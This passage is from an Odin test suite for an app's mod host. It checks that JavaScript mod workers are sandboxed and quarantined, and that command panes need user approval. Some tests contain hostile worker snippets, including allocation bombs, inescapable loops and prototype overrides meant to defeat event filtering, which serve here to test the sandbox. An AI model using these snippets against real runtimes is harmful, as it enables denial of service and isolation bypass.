		testing.expect(t, string(now) == WORKER && !os.exists(fmt.tprintf("%s/%s", dir, MOD_ENTRY_FILE)))
		testing.expect(t, !os.exists(fmt.tprintf("%s/%s", fresh, MOD_MANIFEST_FILE)) && !os.exists(fmt.tprintf("%s/worker", fresh)))
	}

	// the ledger cannot be written: everything is put back, the new worker/ folder too
	ledger_write_fail_hook = proc() -> bool {return true}
	testing.expect(t, !run_command(Mod_Propose{id = "fresh", manifest_toml = mh_toml("fresh"), worker_js = WORKER}, ui).ok)
	ledger_write_fail_hook = nil
	testing.expect(t, !os.exists(fmt.tprintf("%s/%s", fresh, MOD_MANIFEST_FILE)) && !os.exists(fmt.tprintf("%s/worker", fresh)), "rolled back")

	// a first proposal makes the folders; one with panes alone needs no worker and no host
	testing.expect(t, run_command(Mod_Propose{id = "fresh", manifest_toml = mh_toml("fresh"), worker_js = WORKER}, ui).ok)
	ledger_has(t, fresh)
	pane := strings.concatenate({mh_toml("paned", caps = `"exec"`), "[[panes]]\nid = \"p\"\ntitle = \"P\"\nkind = \"command\"\ncommand = \"htop\"\n"}, context.temp_allocator)
	res := run_command(Mod_Propose{id = "paned", manifest_toml = pane}, ui)
	testing.expect(t, res.ok, res.error)
	testing.expect(t, run_command(Mod_Approve{id = "paned"}, ui).ok)
	testing.expect(t, mod_should_run(mod_host.mods["paned"]) && mod_host.mods["paned"].host_mode == .None, "no worker: no host, no token")
	testing.expect(t, strings.contains(mods_ui_bundle_json(), `"command":"htop"`))
	ledger_has(t, fmt.tprintf("%s/mods/paned", fx.dir))
	mh_check(t, "end")
}

@(private = "file")
mh_wait :: proc(done: proc() -> bool, limit := 15 * time.Second) -> bool {
	start := time.tick_now()
	for time.tick_since(start) < limit {
		inbox_drain()
		mod_host_tick()
		if done() do return true
		time.sleep(5 * time.Millisecond)
	}
	return false
}

@(private = "file")
mh_js_state: struct {
	seen: [dynamic]string,
}

// The real host with a JS worker: the manifest's actions exist under its own words, one handler
// serves two, a VM that ran out of memory comes back with a fresh one, and loops and allocation
// bombs are errors that end in the three-strike quarantine, not in a hung or crashed host.
@(test)
mod_js_e2e_real_host :: proc(t: ^testing.T) {
	bin, bin_ok := mod_test_require_host_bin(t)
	if !bin_ok do return
	_, alloc := mh_fx_init(t, "js-e2e", no_spawn = false, with_socket = true)
	context.allocator = alloc
	mod_host_set_bin_override(bin)
	mh_js_state.seen = make([dynamic]string, runtime.heap_allocator())
	defer {
		for s in mh_js_state.seen do delete(s, runtime.heap_allocator())
		delete(mh_js_state.seen)
		mh_js_state.seen = nil
	}
	window.test_event = proc(ev: Event) {
		ce, ok := ev.(Command_Event)
		if !ok do return
		if mc, is_mod := ce.command.(Mod_Command); is_mod && mc.cmd_type == "mod.js_e2e.saw" do append(&mh_js_state.seen, strings.clone(mc.args, runtime.heap_allocator()))
	}
	ui := Caller{kind = .UI}
	toml := strings.concatenate({mh_toml("js_e2e", caps = `"display", "read_state"`), `
[[actions]]
id = "one"
label = "The First"
description = "says so"
handler = "count"
[[actions]]
id = "two"
label = "The Second"
handler = "count"
[[actions]]
id = "bomb"
label = "Bomb"
[[actions]]
id = "spin"
label = "Spin"
`}, context.temp_allocator)
	WORKER :: `
		let n = 0;
		deck.action("count", async (event) => {
			const state = await deck.state();
			await deck.call({type: "mod.js_e2e.saw", args: {id: event.action_id, n: ++n, state: typeof state}});
		});
		deck.action("bomb", () => { const a = []; for (;;) a.push(new Array(1000).fill(a)); });
		deck.action("spin", async () => { await null; for (;;) { try { for (;;) {} } catch {} } });
		deck.action({id: "own", title: "My Own", handler() {}});
	`
	r := run_command(Mod_Propose{id = "js_e2e", manifest_toml = toml, worker_js = WORKER}, ui)
	if !testing.expect(t, r.ok, r.error) do return
	rec := mod_host.mods["js_e2e"]
	if !testing.expectf(t, mh_wait(proc() -> bool {return len(state.mod_actions) == 5}), "%d actions; last error %q", len(state.mod_actions), rec.last_error) do return
	for a in state.mod_actions do if a.action_id == "one" do testing.expect(t, a.title == "The First" && a.subtitle == "says so")
	pid := mod_host.hosts[0].pid

	run :: proc(t: ^testing.T, id: string, loc := #caller_location) {
		res := run_command(Mod_Action{mod_id = "js_e2e", action_id = id}, {kind = .UI})
		testing.expect(t, res.ok, res.error, loc = loc)
	}
	saw :: proc(n: int) -> bool {return len(mh_js_state.seen) == n}
	run(t, "one")
	run(t, "two")
	testing.expect(t, mh_wait(proc() -> bool {return len(mh_js_state.seen) == 2}))
	if !testing.expect(t, saw(2)) do return
	testing.expect(t, strings.contains(mh_js_state.seen[0], `"id":"one"`) && strings.contains(mh_js_state.seen[1], `"id":"two"`) && strings.contains(mh_js_state.seen[1], `"n":2`) && strings.contains(mh_js_state.seen[1], `"state":"object"`), mh_js_state.seen[1])

	run(t, "bomb")
	testing.expect(t, mh_wait(proc() -> bool {return mod_host.mods["js_e2e"].error_count == 1}))
	testing.expect(t, strings.contains(rec.last_error, "memory limit exceeded"), rec.last_error)
	run(t, "one") // the new VM: counting from the start, in the same process
	testing.expect(t, mh_wait(proc() -> bool {return len(mh_js_state.seen) == 3}))
	if !testing.expect(t, saw(3)) do return
	testing.expect(t, strings.contains(mh_js_state.seen[2], `"n":1`), mh_js_state.seen[2])
	testing.expect(t, mh_wait(proc() -> bool {return mod_host.mods["js_e2e"].error_count == 0}), "a handler that works resets the count")
	testing.expect(t, len(mod_host.hosts) == 1 && mod_host.hosts[0].pid == pid)

	run(t, "bomb")
	testing.expect(t, mh_wait(proc() -> bool {return mod_host.mods["js_e2e"].error_count == 1}))
	run(t, "spin")
	testing.expect(t, mh_wait(proc() -> bool {return mod_host.mods["js_e2e"].error_count == 2}))
	testing.expect(t, strings.contains(rec.last_error, "exceeded"), rec.last_error)
	run(t, "spin")
	testing.expect(t, mh_wait(proc() -> bool {return mod_host.mods["js_e2e"].hold == .Blamed}), "three strikes")
	testing.expect(t, mod_host_running_count() == 0 && len(state.mod_actions) == 0)
	mh_check(t, "blamed")
}

// A pane that runs a program can run any program: it asks for exec, whose every version waits for the
// user's approval of its exact bytes, even when the Safety Dial lets agents' mods load by themselves.
@(test)
mod_command_pane_needs_exec_and_approval :: proc(t: ^testing.T) {
	fx, alloc := mh_fx_init(t, "cmdpane", dial = .Free)
	context.allocator = alloc
	ui, agent := Caller{kind = .UI}, Caller{kind = .Control}
	pane :: proc(caps, command: string) -> string {
		return strings.concatenate({mh_toml("cmd", created_by = "agent", caps = caps), "[[panes]]\nid = \"p\"\ntitle = \"P\"\nkind = \"command\"\ncommand = \"", command, "\"\n"}, context.temp_allocator)
	}
	r := run_command(Mod_Propose{id = "cmd", manifest_toml = pane(`"run_process"`, "htop")}, agent)
	testing.expect(t, !r.ok && strings.contains(r.error, "needs the exec"), r.error)
	testing.expect(t, !os.exists(fmt.tprintf("%s/mods/cmd/%s", fx.dir, MOD_MANIFEST_FILE)))

	for command in ([]string{"htop", "sh"}) { // the first version, then a new one of an approved mod
		r = run_command(Mod_Propose{id = "cmd", manifest_toml = pane(`"exec"`, command)}, agent)
		testing.expect(t, r.ok, r.error)
		m := mod_host.mods["cmd"]
		if !testing.expect(t, m != nil && m.has_candidate, "Free: it waits all the same") do return
		shown := fmt.tprintf(`"command":"%s"`, command)
		testing.expect(t, !strings.contains(mods_ui_bundle_json(), shown), "nothing of it goes to the window")
		testing.expect(t, .Exec in m.candidate.manifest.capabilities, "what makes the approval say Can run any command on this Mac")
		testing.expect(t, !run_command(Mod_Approve{id = "cmd", hash = m.candidate.hash}, agent).ok, "an agent does not approve")
		testing.expect(t, run_command(Mod_Approve{id = "cmd", hash = m.candidate.hash}, ui).ok)
		testing.expect(t, strings.contains(mods_ui_bundle_json(), shown))
	}
	mh_check(t, "command pane")
}

// A mod that had two versions without a worker, then got one of either kind: a revert has no version
// it could write back, so it says so and disables the mod, rather than fail on the old one.
@(test)
mod_first_worker_forgets_a_workerless_backup :: proc(t: ^testing.T) {
	fx, alloc := mh_fx_init(t, "firstworker")
	context.allocator = alloc
	ui := Caller{kind = .UI}
	for kind in ([]string{"js", "lua"}) {
		id := fmt.tprintf("gains-%s", kind)
		dir := mh_write_js_mod(t, fx.dir, id, mh_toml(id), "", {{"main.js", "export default 1;\n"}})
		testing.expect(t, run_command(Mod_Reload{id = id}, ui).ok)
		testing.expect(t, run_command(Mod_Propose{id = id, manifest_toml = mh_toml(id, ver = "2")}, ui).ok)
		m := mod_host.mods[id]
		testing.expect(t, m.has_prev_backup, "a version without a worker can be put back over one")
		v3 := Mod_Propose{id = id, manifest_toml = mh_toml(id, ver = "3")}
		if kind == "js" do v3.worker_js = "deck.log(1);\n"
		else do v3.init_lua = "return 1\n"
		r := run_command(v3, ui)
		testing.expect(t, r.ok, r.error)
		testing.expectf(t, !m.has_prev_backup, "%s: no backup that cannot be written back", id)
		r = run_command(Mod_Revert{id = id}, ui)
		testing.expectf(t, r.ok && strings.contains(r.data, `"reverted":false`), "%s: %s %s", id, r.error, r.data)
		testing.expect(t, m.hold == .Disabled && os.exists(fmt.tprintf("%s/%s", dir, kind == "js" ? MOD_WORKER_FILE : MOD_ENTRY_FILE)))
	}
	mh_check(t, "first worker")
}

// The real mod host against a socket of ours (as mod_host_e2e_wire_buffering), for what a healthy
// core never lets it show.
@(private = "file")
Mh_Peer :: struct {
	pid:               posix.pid_t,
	lfd, cfd:          posix.FD,
	keepalive:         posix.FD,
	buf:               [dynamic]u8, // temp
}

// Starts it with one JS mod and answers its hello and subscribe.
@(private = "file")
mh_peer_start :: proc(t: ^testing.T, fx: Mh_Fx, bin, id, source, events: string, caps := `"display","read_state"`) -> (p: Mh_Peer, ok: bool) {
	p.lfd, p.cfd, p.keepalive = -1, -1, -1
	p.buf.allocator = context.temp_allocator
	sock := fmt.tprintf("%s/%s.sock", fx.sock_dir, id)
	p.lfd = sock_listen(sock) or_return
	ka: [2]posix.FD
	if posix.pipe(&ka) != .OK do return
	p.keepalive = ka[1]
	defer posix.close(ka[0])
	posix.fcntl(ka[1], .SETFD, posix.FD_CLOEXEC)
	b := strings.builder_make(context.temp_allocator)
	strings.write_string(&b, `{"socket_path":`)
	json_quote(&b, sock)
	fmt.sbprintf(&b, `,"keepalive_fd":%d,"mods":[{{"id":"%s","lang":"js","events":%s,"source":`, int(ka[0]), id, events)
	json_quote(&b, source)
	fmt.sbprintf(&b, `,"token":"t","caps":[%s]}}]}}`, caps)
	cfg := mod_create_mem_file_fd(strings.to_string(b)) or_return
	defer posix.close(cfg)
	posix.fcntl(cfg, .SETFD, 0)
	cbin := strings.clone_to_cstring(bin, context.temp_allocator)
	argv := [4]cstring{cbin, "--config-fd", strings.clone_to_cstring(fmt.tprintf("%d", int(cfg)), context.temp_allocator), nil}
	p.pid = posix.fork()
	if p.pid == 0 {
		for fd := posix.FD(3); fd < posix.FD(1024); fd += 1 do if fd != cfg && fd != ka[0] do posix.close(fd)
		posix.execv(cbin, raw_data(argv[:]))
		posix._exit(127)
	}
	if p.pid < 0 || !sock_wait_readable(p.lfd, 5000) do return
	p.cfd = posix.accept(p.lfd, nil, nil)
	if p.cfd < 0 do return
	testing.expect(t, strings.contains(mh_fake_read_line(p.cfd, &p.buf), `"type":"hello"`))
	mh_peer_send(&p, `{"id":"h","v":1,"type":"result","result":{"ok":true}}`)
	testing.expect(t, strings.contains(mh_fake_read_line(p.cfd, &p.buf), `"type":"subscribe"`))
	mh_peer_send(&p, `{"id":"sub","v":1,"type":"result","result":{"ok":true,"data":{"seq":1}}}`)
	return p, true
}

@(private = "file")
mh_peer_send :: proc(p: ^Mh_Peer, line: string) {
	sock_write_all(p.cfd, transmute([]u8)strings.concatenate({line, "\n"}, context.temp_allocator))
}

// The next command, answered with result; "" when the host closed the connection (or said nothing).
@(private = "file")
mh_peer_command :: proc(p: ^Mh_Peer, result: string) -> string {
	line := mh_fake_read_line(p.cfd, &p.buf, timeout_s = 5)
	if line != "" do mh_peer_send(p, fmt.tprintf(`{{"id":"%s","v":1,"type":"result","result":%s}}`, json_path(line, "id"), result))
	return line
}

// Whether the host ends by itself, with status 0 (its only mod is gone).
@(private = "file")
mh_peer_ended :: proc(p: ^Mh_Peer) -> bool {
	start := time.tick_now()
	for time.tick_since(start) < 5 * time.Second {
		st: i32
		if posix.waitpid(p.pid, &st, {.NOHANG}) == p.pid {
			p.pid = 0
			return posix.WIFEXITED(st) && posix.WEXITSTATUS(st) == 0
		}
		time.sleep(5 * time.Millisecond)
	}
	return false
}

@(private = "file")
mh_peer_stop :: proc(p: ^Mh_Peer) {
	for fd in ([]posix.FD{p.cfd, p.lfd, p.keepalive}) do if fd >= 0 do posix.close(fd)
	if p.pid > 0 {
		posix.kill(p.pid, .SIGKILL)
		st: i32
		posix.waitpid(p.pid, &st, {})
	}
}

// A VM out of memory: a new one while the mod may run; none when that error disabled it; and when the
// new one does not load, the mod leaves the host instead of staying in it without a VM.
@(test)
mod_host_out_of_memory_reload_or_removal :: proc(t: ^testing.T) {
	bin, bin_ok := mod_test_require_host_bin(t)
	if !bin_ok do return
	fx, alloc := mh_fx_init(t, "oomhost")
	context.allocator = alloc
	OK :: `{"ok":true,"data":{"mod_id":"oom","disabled":false}}`
	WORKER :: `
		deck.action({id: "bomb", title: "Bomb", handler() { const a = []; for (;;) a.push(new Array(1000).fill(a)) }});`

	{ // the third strike
		p, ok := mh_peer_start(t, fx, bin, "oom-off", WORKER, "[]")
		defer mh_peer_stop(&p)
		if !testing.expect(t, ok, "the host connects") do return
		testing.expect(t, strings.contains(mh_peer_command(&p, `{"ok":true}`), "mod_register_action"))
		mh_peer_send(&p, `{"type":"event","seq":2,"event":"mod.action","mod_id":"oom-off","action_id":"bomb"}`)
		report := mh_peer_command(&p, `{"ok":true,"data":{"mod_id":"oom-off","disabled":true}}`)
		testing.expect(t, strings.contains(report, "mod_report_error") && strings.contains(report, "memory limit exceeded"), report)
		again := mh_peer_command(&p, `{"ok":true}`)
		testing.expect(t, again == "", again) // the source does not run again
		testing.expect(t, mh_peer_ended(&p), "the mod left the host")
	}
	{ // still allowed: a new VM; the second time its load is refused
		p, ok := mh_peer_start(t, fx, bin, "oom-load", WORKER, "[]")
		defer mh_peer_stop(&p)
		if !testing.expect(t, ok, "the host connects") do return
		testing.expect(t, strings.contains(mh_peer_command(&p, `{"ok":true}`), "mod_register_action"))
		for loads in ([]bool{true, false}) {
			mh_peer_send(&p, `{"type":"event","seq":2,"event":"mod.action","mod_id":"oom-load","action_id":"bomb"}`)
			testing.expect(t, strings.contains(mh_peer_command(&p, OK), "memory limit exceeded"))
			testing.expect(t, strings.contains(mh_peer_command(&p, loads ? `{"ok":true}` : `{"ok":false,"error":"no"}`), "mod_register_action"), "a new VM")
		}
		report := mh_peer_command(&p, OK)
		testing.expect(t, strings.contains(report, `"kind":"load"`), report)
		testing.expect(t, mh_peer_ended(&p), "the mod left the host")
	}
	{ // core is gone (or the token is): the mod leaves, holding nothing (mods_remove asserts it)
		p, ok := mh_peer_start(t, fx, bin, "oom-gone", WORKER, "[]")
		defer mh_peer_stop(&p)
		if !testing.expect(t, ok, "the host connects") do return
		testing.expect(t, strings.contains(mh_peer_command(&p, `{"ok":true}`), "mod_register_action"))
		posix.close(p.lfd)
		posix.close(p.cfd)
		p.lfd, p.cfd = -1, -1
		testing.expect(t, mh_peer_ended(&p), "the mod left the host")
	}
}

// A core that refuses a mod's reports (one before every mod could report its own errors: it asked for
// display) never counts them: the host's own count stops the mod at the third in a row, whether or not
// they cost it its VM.
@(test)
mod_host_stops_a_mod_whose_reports_are_refused :: proc(t: ^testing.T) {
	bin, bin_ok := mod_test_require_host_bin(t)
	if !bin_ok do return
	needs, _ := mod_cap_for_command("mod_report_error", .Own_Session)
	testing.expect_value(t, needs, Mod_Cap.Display)
	fx, alloc := mh_fx_init(t, "refused")
	context.allocator = alloc
	for tc in ([][3]string{
		{"ref-oom", `const a = []; for (;;) a.push(new Array(1000).fill(a))`, "memory limit exceeded"},
		{"ref-throw", `throw new Error("boom")`, "boom"},
	}) {
		p, ok := mh_peer_start(t, fx, bin, tc[0], fmt.tprintf(`deck.on("tab.opened", () => {{ %s }});`, tc[1]), `["tab.opened"]`, caps = `"read_state"`)
		defer mh_peer_stop(&p)
		if !testing.expect(t, ok, "the host connects") do return
		for seq in 2 ..= 6 do mh_peer_send(&p, fmt.tprintf(`{{"type":"event","seq":%d,"event":"tab.opened"}}`, seq))
		reports := 0
		for reports < 6 {
			report := mh_peer_command(&p, `{"ok":false,"error":"this mod does not have the display capability"}`)
			if report == "" do break
			reports += 1
			testing.expect(t, strings.contains(report, "mod_report_error") && strings.contains(report, tc[2]), report)
		}
		testing.expectf(t, reports == 3, "%s: %d reports", tc[0], reports)
		testing.expect(t, mh_peer_ended(&p), "the mod left the host")
	}
}

// Core forwards every event a read_state token may see; the host gives the worker only those its
// mod.toml declares, though the worker made every string match every other.
@(test)
mod_host_filters_undeclared_events :: proc(t: ^testing.T) {
	bin, bin_ok := mod_test_require_host_bin(t)
	if !bin_ok do return
	fx, alloc := mh_fx_init(t, "evfilter")
	context.allocator = alloc
	p, ok := mh_peer_start(t, fx, bin, "evf", `
		const yes = () => true;
		String.prototype.startsWith = String.prototype.endsWith = Array.prototype.includes = Array.prototype.some = Set.prototype.has = yes;
		const saw = (event) => deck.call({type: "mod.evf.saw", args: {event: event.event}});
		for (const name of ["*", "job.finished"]) try { deck.on(name, saw) } catch {}
		deck.on("tab.*", saw);`, `["tab.*"]`)
	defer mh_peer_stop(&p)
	if !testing.expect(t, ok, "the host connects") do return
	for name, i in ([]string{"job.finished", "session.idle", "tab.opened"}) do mh_peer_send(&p, fmt.tprintf(`{{"type":"event","seq":%d,"event":"%s"}}`, i + 2, name))
	first := mh_peer_command(&p, `{"ok":true}`)
	testing.expect(t, strings.contains(first, "mod.evf.saw") && strings.contains(first, `"event":"tab.opened"`), first)
}
